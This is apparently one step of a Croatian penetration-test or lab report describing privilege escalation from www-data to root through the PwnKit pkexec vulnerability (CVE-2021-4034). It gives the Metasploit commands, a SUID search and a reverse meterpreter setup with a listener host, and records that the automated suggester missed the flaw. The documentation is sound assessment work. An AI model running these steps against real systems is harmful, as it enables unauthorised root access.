# E04 - Eskalacija privilegija preko PwnKit (CVE-2021-4034)

**Cilj:** s ograničenog korisnika www-data (iz E03) doći do root prava.

**Preduvjeti:** aktivna shell sesija iz E03, SUID binarnik /usr/bin/pkexec prisutan na meti.

**Alat:** Metasploit Framework (local_exploit_suggester + cve_2021_4034_pwnkit_lpe_pkexec)

**Postupak:**

    background
    use post/multi/recon/local_exploit_suggester
    set SESSION <id>
    run
    # automatski alat je provjerio 260 modula i NIJE prepoznao pkexec kao ranjiv
    # ručno smo ga pronašli preko: find / -perm -4000 -type f
    use exploit/linux/local/cve_2021_4034_pwnkit_lpe_pkexec
    set SESSION <id>
    set LHOST 10.10.10.10
    run

**Ishod:** otvorena meterpreter sesija s root pravima, potvrđeno s getuid -> Server username: root.

**Dokazi:** evidence/E04/capture.pcap

**Ograničenja:** automatski "exploit suggester" (260 provjera) nije prepoznao ovu ranjivost iako je meta bila ranjiva - zanimljiv primjer gdje ručna provjera (pregled SUID binarnika) nadmašuje automatski alat.

**Napadni put:** E01 (izviđanje) -> E03 (exploit, www-data) -> E04 (eskalacija, root). E02 (Nuclei skeniranje ranjivosti) se nadovezuje između E01 i E03 i trenutno se ponovno izvodi.
